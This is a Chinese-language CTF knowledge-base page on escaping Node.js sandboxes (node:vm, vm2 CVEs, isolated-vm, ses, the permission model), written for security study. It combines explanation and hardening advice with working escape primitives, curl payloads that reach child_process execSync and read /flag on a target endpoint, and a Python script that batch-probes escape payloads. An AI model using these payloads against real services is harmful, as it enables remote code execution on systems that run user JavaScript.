---
title: CTF Web - Node 沙箱逃逸（vm / vm2 / isolated-vm）
categories: ["web"]
topics:
  - node:vm 不是安全边界
  - vm2 逃逸与 CVE
  - isolated-vm 泄漏面
  - ses/lockdown 与替代方案
  - Node 权限模型
  - 沙箱逃逸判定流程
signals:
  - node:vm
  - vm2
  - runInNewContext
  - this.constructor.constructor
  - --experimental-permission
  - ERR_ACCESS_DENIED
load_when: 遇到把用户 JS 丢进 vm/vm2/isolated-vm 的题目或接口（在线计算器、规则引擎、插件沙箱），需要判断能否逃逸到 Node 进程或确认权限边界时。
---

# CTF Web - Node 沙箱逃逸（vm / vm2 / isolated-vm）

> **适用版本**: Node.js 16–24（`node:vm` 行为稳定）、vm2 ≤3.9.19 与 3.10–3.12、isolated-vm 4.x/5.x、ses/lockdown 1.x
> **最后更新**: 2026-12-06
> **覆盖**: `node:vm` 逃逸原语、vm2 四个已知 CVE 与停更、isolated-vm 的回调泄漏、safe-eval/eval5/ses 对比、Node 权限模型、判定流程
> **边界**: Node/Python 通用 RCE（原型链、`child_process`）见 `knowledge/web-node-python-rce.md`；本文只讲"沙箱内 → 沙箱外"这一跳
> **参考**: Node 官方文档、NVD、vm2 仓库与 exploit gist 共 9 条，见文末

---

## 识别与 Triage

先回答两个问题：**这段 JS 在哪跑**（浏览器 / `node:vm` / vm2 / isolated-vm / 真进程），**逃出去能得到什么**（只有这一个进程，还是整台机器）。

1. 报错特征：`SyntaxError: Unexpected identifier` 里带 `at ContextifiedObject` → `node:vm`；`vm2` 专属错误 `VMError: ...` / `Error: Code generation from strings disallowed`；`isolated-vm` 抛 `Error: Script execution timed out` 且进程存活。
2. 能力探测：`typeof require`、`typeof process`、`typeof module`、`this.constructor.constructor('return typeof process')()`。
3. 版本情报：`package.json` 泄露、`node_modules/vm2/package.json`、`/proc/1/cmdline`、`process.versions.v8`。
4. 进程边界：看启动命令里有没有 `--permission`、`--allow-fs-read`，以及是否在容器/`seccomp` 内。

| 现象 | 推断 | 下一步 |
|------|------|--------|
| `require` 未定义但 `this.constructor.constructor` 可用 | 裸 `node:vm` | 直接取 `process` |
| `VMError` + `Code generation from strings disallowed` | vm2 且关了 codegen | 试 CVE-2023-32314 的 `Proxy` 链 |
| `process.versions.v8` 可见 | 已在宿主 realm | 直接 `child_process` |
| `--permission` 报 `ERR_ACCESS_DENIED` | 权限模型开着 | 找已授权路径/已开 fd 绕过 |

---

## 核心知识点

### node:vm 不是安全边界

- 官方文档原话：`node:vm` 模块**不是安全机制**，不要用它运行不可信代码；它的用途是"跑一段需要独立上下文的代码"，不是隔离。
- 原因：`vm.createContext` 只换全局对象，不换 V8 isolate；宿主与脚本共享同一个 isolate 与同一套 C++ 内建，realm 之间的对象引用天然互通。
- `runInThisContext` 直接共享全局，等于没隔离；`runInNewContext`/`createContext` 才换全局，但仍能靠构造器链回去。

### 经典逃逸原语

```js
// 1) 走构造器链回宿主 realm（sandbox 是最常见写法：vm.runInNewContext(userCode, {})）
this.constructor.constructor('return process')()
// 2) 显式要 global
this.constructor.constructor('return global')()
// 3) 从任意宿主对象反推：把参数里的对象当跳板
(arg => arg.constructor.constructor('return process')())({})
// 4) 拿到 process 后要 require
process.mainModule.require('child_process').execSync('id').toString()
// 5) mainModule 不可用时走模块系统
process.binding('spawn_sync') // 低版本；高版本用 module.constructor._load
```

- 关键点：`Function` 构造器创建的函数**在创建它的 realm 里执行**，所以只要拿到宿主的 `Function`，就能在宿主作用域里 `return process`。
- `codeGeneration: { strings: false, wasm: false }` 只挡 `eval`/`Function` 的字符串编译，**挡不住已经泄漏的宿主函数引用**（如 `console.log.constructor`、传入的回调）。
- 最小验证：`this.constructor.constructor('return globalThis')().process ? 'HOST_REALM' : 'SANDBOXED'`，拿到宿主 realm 再谈 RCE。

### vm2 与它的 CVE

vm2 当年靠 `Proxy` 包裹宿主对象 + `catchClause` 改写异常来模仿隔离，逃逸史就是"找到一处没被 Proxy 或异常重写覆盖的路径"：

| CVE | 影响版本 | 逃逸原理 | 备注 |
|-----|----------|----------|------|
| CVE-2022-36067 | ≤3.9.10 | 异常/堆栈处理路径逃逸 | 3.9.11 修复（需按 NVD 复核） |
| CVE-2023-29017 | <3.9.15 | 未处理的 async error 走 `Error.prepareStackTrace`，拿到宿主对象 | GHSA-7jxr-cg7f-gpgv |
| CVE-2023-32314 | ≤3.9.17 | `Proxy` 的 `getPrototypeOf`/`ownKeys` 组合意外产出**宿主对象** | GHSA-whpj-8f3w-67p5，CVSS 10.0 |
| CVE-2023-37466 | ≤3.9.19 | `Promise` handler 用 `Symbol.species` 绕过包装，异步回调落在宿主 | GHSA-cchq-frgv-rjh5，CVSS 9.8 |

- 共性套路：**异步**（`Promise`/`queueMicrotask`/`setTimeout` 回调）+ **异常对象**（`prepareStackTrace`、`stack` getter）+ **Proxy 陷阱**，三者任一没被包装就能把宿主对象递进沙箱。
- 版本判断要按 npm 真实版本：NVD 把 CVE-2023-37466 的 patched 写成 3.10.0，而 npm 上 `vm2` 已到 **3.12.2**，中间还有同类修复，**不能用 NVD 的 patched 字段当唯一依据**。
- 2023-11 起 vm2 停止维护（仓库 README 与 npm deprecate 均声明"包含严重漏洞、不再修复"），所以现代题里见到 vm2 基本等于"可打"。

### isolated-vm 的泄漏面

- 真隔离：`isolated-vm` 每个 `Isolate` 是独立 V8 isolate（独立堆、独立 GC），脚本里拿不到宿主对象引用，只有 `ExternalCopy`/`Reference` 两个显式通道。
- `ExternalCopy`：把宿主值**拷进** isolate（`new ivm.ExternalCopy(obj).copyInto()`）。若 `obj` 带 getter/`toJSON`，拷贝时会**在宿主侧执行**，可被脚本反复触发放大。
- `Reference`：把宿主函数暴露给脚本（`context.global.set('cb', new ivm.Reference(myFn))`）。脚本调 `cb.applySync(...)` 时参数由脚本控制；宿主函数里若 `JSON.parse`、`eval`、拼 SQL/命令、或把参数当对象解构，就等于把边界让出去。
- 其它惯例：`timeout` 必须设（否则死循环拖死进程）；`context.eval(code, { timeout, copy: true })` 的 `copy` 决定返回是否要 `ExternalCopy`；`memoryLimit` 限制堆。

### safe-eval / eval5 / ses

| 方案 | 本质 | 是否安全边界 |
|------|------|--------------|
| `safe-eval` | 包了 `node:vm` | 否，继承 vm 全部逃逸面 |
| `eval5` | 纯 JS 解释器 | 抗原型逃逸较好，但宿主桥（注入的对象/函数）仍可泄漏 |
| `ses` + `lockdown()` | 冻结/硬化内建（taming） | 设计上是硬化层，但要求任何代码执行前调用，且会破坏依赖 `prototype` 的库 |
| `isolated-vm` | 独立 V8 isolate | 是，泄漏只在 `ExternalCopy`/`Reference` |
| `--permission` | 进程级资源白名单 | 官方明说不防恶意代码，只防误操作 |

- `ses` 的 `Compartment` 提供 realm 隔离并可限制 `endowments`；`lockdown()` 之后 `Object.prototype` 等被冻结，原型链逃逸基本失效，但"宿主给的功能"仍是攻击面。
- 判断"题目用的是哪种"看报错文本与全局对象特征，比看 `package.json` 更可靠。

### Node 权限模型

- v20.0.0 引入 `--experimental-permission`；**v22.13.0 起不再实验，flag 更名 `--permission`**（Stability 2）。
- 白名单 flag：`--allow-fs-read`、`--allow-fs-write`、`--allow-child-process`、`--allow-worker`、`--allow-addons`、`--allow-wasi`；运行时 API `process.permission.has('fs.read', '/path')`。
- 典型报错：`code: 'ERR_ACCESS_DENIED'`、`permission: 'FileSystemRead'`、`resource: '/home/user/index.js'`，消息 `Error: Access to this API has been restricted`。
- 已知绕过/限制（官方文档列出）：不继承到 worker thread；符号链接会被跟随到未授权路径；`--env-file`/`--openssl-config` 在权限初始化前读取故不受约束；**用已打开的 fd 走 `fs` 可绕过**；不保证 `node:sqlite` 等其它途径被拦。
- 结论：权限模型是"防手滑"的 seat belt，官方明说"恶意代码可以绕过"。CTF 里它只用来提高门槛，不能当沙箱结论。

### 判定：业务 sandbox vs 进程边界

- **业务 sandbox**：应用自己用 `vm`/`vm2` 跑用户代码，逃出去 = 拿到该 Node 进程的 `require`，进而 `child_process`。（绝大多数题目）
- **进程边界**：`--permission` 白名单、容器 `seccomp`/只读根、独立用户、独立 pod。逃出业务 sandbox **不等于**突破进程边界；要继续看 `/proc/1/cmdline`、`/proc/self/status`、挂载表、`process.permission.has()`。
- 顺序：先确认 realm（宿主的 `Function`），再确认能力（`require`/`process`），最后确认资源（fs/网络/子进程）。

---

## 攻击链与解题流程

### Step 1: 确认执行环境

**目的**: 判定是浏览器、`node:vm`、vm2 还是真进程。

**命令**:

```bash
# 常见接口形态：把 code 丢给后端 eval
curl -s -X POST 'http://T/api/run' -H 'Content-Type: application/json' \
     -d '{"code":"[typeof process, typeof require, typeof globalThis]"}' | head -c 300
curl -s 'http://T/package.json' | head -c 300
```

**失败分支**:
- 返回 `object`/`undefined`/`function` 三元组且 `process` 是 object → 已在宿主，直接 Step 4。
- 全 `undefined` → 极可能 vm2 + `codeGeneration` 限制，转 Step 3 打 CVE 链。
- 输出像浏览器（`window` 存在）→ 是前端 eval，换打 DOM XSS 而不是 RCE。

### Step 2: 裸 `node:vm` 直接取 process

**目的**: 用构造器链一步到宿主。

**命令**:

```bash
curl -s -X POST 'http://T/api/run' -H 'Content-Type: application/json' \
     -d '{"code":"this.constructor.constructor(\"return process.version\")()"}'
curl -s -X POST 'http://T/api/run' -H 'Content-Type: application/json' \
     -d '{"code":"this.constructor.constructor(\"return process.mainModule.require(\\\"child_process\\\").execSync(\\\"id\\\").toString()\")()"}'
```

**失败分支**:
- `TypeError: this.constructor.constructor is not a function` → 有 `Proxy` 包装（vm2），转 Step 3。
- 报 `process is not defined` → `Function` 被沙箱化，试 `console.log.constructor('return process')()`。
- 报 `Code generation from strings disallowed` → 字符串编译被禁，改走 Step 3 的异常/Proxy 链。

### Step 3: vm2 逃逸（异步 + 异常 + Proxy）

**目的**: 借未包装的异步回调和异常对象拿到宿主对象引用。

**命令**:

```bash
# 判断是否 vm2 且版本区间（先看报错文本）
curl -s -X POST 'http://T/api/run' -H 'Content-Type: application/json' \
     -d '{"code":"try{null.x}catch(e){e.constructor.constructor(\"return 1\")()}"}'
# 触发 async 路径
curl -s -X POST 'http://T/api/run' -H 'Content-Type: application/json' \
     -d '{"code":"Promise.resolve().then(()=>{throw new Error(\"x\")}).catch(e=>e.constructor.constructor(\"return process.version\")())"}'
```

**失败分支**:
- 拿到的是 `VMError` 包装对象 → 该路径已被 patch，换 `Proxy` 或 `Symbol.species` 路线（按版本选）。
- `Error.prepareStackTrace` 被禁用 → 改 `queueMicrotask`/`setTimeout` 回调路径。
- 版本 ≥3.10 且全部失败 → 大概率已修，转 Step 5（找宿主回调泄漏）。

### Step 4: 从 process 到命令执行

**目的**: 在宿主 realm 里落命令、读文件、找 flag。

**命令**:

```bash
curl -s -X POST 'http://T/api/run' -H 'Content-Type: application/json' \
     -d '{"code":"this.constructor.constructor(\"return require(\\\"fs\\\").readFileSync(\\\"/flag\\\",\\\"utf8\\\")\")()"}'
```

**失败分支**:
- `require is not defined` → 用 `process.mainModule.require`、`module.constructor._load`。
- `EACCES`/`ERR_ACCESS_DENIED` → 权限模型或只读挂载，转 Step 6 找授权路径。
- 有命令执行但无回显 → `execSync(...).toString()` 或写文件到 webroot 再取。

### Step 5: isolated-vm：盯 ExternalCopy 与 Reference

**目的**: 找到宿主主动暴露的函数，让它在宿主侧执行危险动作。

**命令**:

```bash
# 试探脚本能看到哪些宿主给的全局
curl -s -X POST 'http://T/api/run' -H 'Content-Type: application/json' \
     -d '{"code":"Object.getOwnPropertyNames(globalThis)"}'
# 若存在回调引用，观察它如何被调用
curl -s -X POST 'http://T/api/run' -H 'Content-Type: application/json' \
     -d '{"code":"globalThis.cb && globalThis.cb.applySync(undefined,[\"id\"])"}'
```

**失败分支**:
- 全局只有一个 `JSON`/`Math` → 无可利用通道，本题不是沙箱逃逸。
- 回调存在但返回 `undefined` → 传参格式不对，试 `applySyncPromise` 或数组包对象。
- `ExternalCopy` 拷贝时报 getter 错误 → 说明宿主对象带 getter，可反复触发做 DoS 或侧信道。

### Step 6: 判断进程边界并落地

**目的**: 区分"逃出业务 sandbox"与"突破进程边界"，找真正能拿 flag 的路径。

**命令**:

```bash
curl -s -X POST 'http://T/api/run' -H 'Content-Type: application/json' \
     -d '{"code":"[process.argv, process.env.FLAG_PATH, process.permission && process.permission.has(\"fs.read\",\"/\")]"}'
curl -s -X POST 'http://T/api/run' -H 'Content-Type: application/json' \
     -d '{"code":"require(\"fs\").readdirSync(\"/\").join(\",\")"}'
```

**失败分支**:
- `permission.has` 返回 false → 权限模型生效，找已授权的前缀（`--allow-fs-read` 的目录、`process.argv` 里的入口）。
- 只能读入口脚本 → 用已打开 fd：`fs.readFileSync('/proc/self/fd/3')` 试；全封死则放弃 RCE，回业务层（越权、模板注入）。

---

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
|------|----------|------|
| 构造器链 | 裸 `node:vm` | `this.constructor.constructor('return process')()` |
| 回调当跳板 | 宿主传入函数/对象 | `fn.constructor.constructor(...)` 回宿主 |
| `runInThisContext` | 共享全局 | 直接 `process`，无需逃逸 |
| 异常路径 | vm2 未包装 `Error` | `prepareStackTrace`、`stack` getter |
| Proxy 陷阱 | vm2 ≤3.9.17 | `getPrototypeOf`/`ownKeys` 产出宿主对象 |
| Promise species | vm2 ≤3.9.19 | `Symbol.species` 绕过包装，异步回调落宿主 |
| `codeGeneration` 绕过 | 禁字符串编译 | 找已存在的宿主 `Function` 引用，不求新编译 |
| isolated-vm 回调 | `Reference` 暴露宿主函数 | 参数可控 → 宿主侧注入 |
| ExternalCopy getter | 拷贝带 getter 的对象 | 拷贝期间在宿主执行，可探测/DoS |
| 权限模型绕过 | `--permission` 开启 | 已开 fd、符号链接、worker 不继承 |

---

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|------|------|------|
| Python | 3.10+ | 批量试 payload |
| requests | 2.31+ | 提交 code 字段 |
| Node.js | 20+/22+ | 本地复现 `node:vm` 与 vm2 行为 |
| npm `vm2` | 3.9.x（对照用） | 复现 CVE 链，勿用于生产 |

### 逃逸原语批量探测

```python
#!/usr/bin/env python3
# jsb_probe.py —— 对「把 code 丢进沙箱」的接口逐条试逃逸原语
import json, sys, requests

URL = sys.argv[1]
FIELD = sys.argv[2] if len(sys.argv) > 2 else 'code'
S = requests.Session()
S.headers['Content-Type'] = 'application/json'

PAYLOADS = [
    ('env', 'JSON.stringify([typeof process, typeof require, typeof module])'),
    ('ctor', 'this.constructor.constructor("return typeof process")()'),
    ('ctor-global', 'this.constructor.constructor("return typeof globalThis")()'),
    ('obj-bridge', '({}).constructor.constructor("return typeof process")()'),
    ('console', 'console.log.constructor("return typeof process")()'),
    ('async-err', 'Promise.resolve().then(()=>{throw new Error("x")})'
                  '.catch(e=>e.constructor.constructor("return typeof process")())'),
    ('proxy', 'typeof Proxy + ":" + typeof Promise'),
]

def run(tag, code):
    try:
        r = S.post(URL, data=json.dumps({FIELD: code}), timeout=10)
        print(f'{tag:12} {r.status_code} {r.text[:160]}')
    except Exception as e:
        print(f'{tag:12} ERR {e}')

if __name__ == '__main__':
    for tag, code in PAYLOADS:
        run(tag, code)
```

---

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|--------|------|----------|
| 把 `node:vm` 当沙箱 / 拿到 `process` 就写结论 | 以为隔离了、以为已 RCE | 官方说它不是安全机制；还要 `require` 或 `child_process` 才算 |
| `typeof require` 是 undefined 就放弃 | 误判不可达 | 用 `process.mainModule.require` 或 `module.constructor._load` |
| 直接上 `Promise` 链不看版本 | 全部返回 `VMError` | 先定 vm2 版本再选 CVE 路线 |
| 相信 NVD 的 patched 版本 | 3.10.0 以为安全 | npm 实际到 3.12.2，中间仍有修复 |
| 认为 `timeout` 是隔离 | 死循环被中断就以为安全 | timeout 只中断执行，不换 realm |
| 把 `--permission` 当沙箱 | 以为挡住 RCE | 官方说恶意代码可绕过，只有 fd/符号链接等具体缺口 |
| 忘了 worker 不继承权限 | 以为 worker 也受限 | 权限模型不继承到 worker thread |
| 只测同步路径 | vm2 上全失败 | 异步（Promise/microtask/异常）才是主要逃逸面 |

---

## 进阶方向

1. **vm2 链复现**：`Proxy` 的 `getPrototypeOf` + `ownKeys` 组合，配合 `Symbol.toStringTag` 让包装器返回宿主对象；对照 GHSA-whpj-8f3w-67p5 的 gist。
2. **异常栈利用**：`Error.prepareStackTrace` 的 `CallSite` 对象常带宿主函数引用，是 2023 系列的核心。
3. **isolated-vm 加固**：所有 `Reference` 回调做白名单参数校验、`ExternalCopy` 只拷纯数据（`{}`/`[]`/原始类型）。
4. **ses 实战**：`lockdown()` 后测 `Object.prototype` 是否被冻结、`Compartment` 的 `endowments` 是否给多了。
5. **进程边界**：`/proc/self/status`（`CapEff`）、`/proc/1/cmdline`、`/sys/fs/cgroup`、`process.permission.has('child_process')` 判断容器与权限模型。

---

## 参考来源

- Node.js `vm` 文档（"not a security mechanism"）: https://nodejs.org/api/vm.html （访问于 2026-12-06）
- Node.js Permissions（`--permission`、`--allow-fs-read`、约束与绕过）: https://nodejs.org/api/permissions.html （访问于 2026-12-06）
- vm2 仓库（停更声明与安全提醒）: https://github.com/patriksimek/vm2 （访问于 2026-12-06）
- NVD CVE-2023-37466（`Promise` 原型链逃逸）: https://nvd.nist.gov/vuln/detail/CVE-2023-37466 （访问于 2026-12-06）
- NVD CVE-2023-32314（`Proxy` 逃逸）: https://nvd.nist.gov/vuln/detail/CVE-2023-32314 （访问于 2026-12-06）
- NVD CVE-2023-29017（`Error.prepareStackTrace` 逃逸）: https://nvd.nist.gov/vuln/detail/CVE-2023-29017 （访问于 2026-12-06）
- CVE-2023-32314 公开 exploit gist: https://gist.github.com/arkark/e9f5cf5782dec8321095be3e52acf5ac （访问于 2026-12-06）
- isolated-vm 仓库（`ExternalCopy`/`Reference` 用法）: https://github.com/laverdet/isolated-vm （访问于 2026-12-06）
- ses / lockdown（Agoric SES）: https://github.com/endojs/endo/tree/master/packages/ses （访问于 2026-12-06）
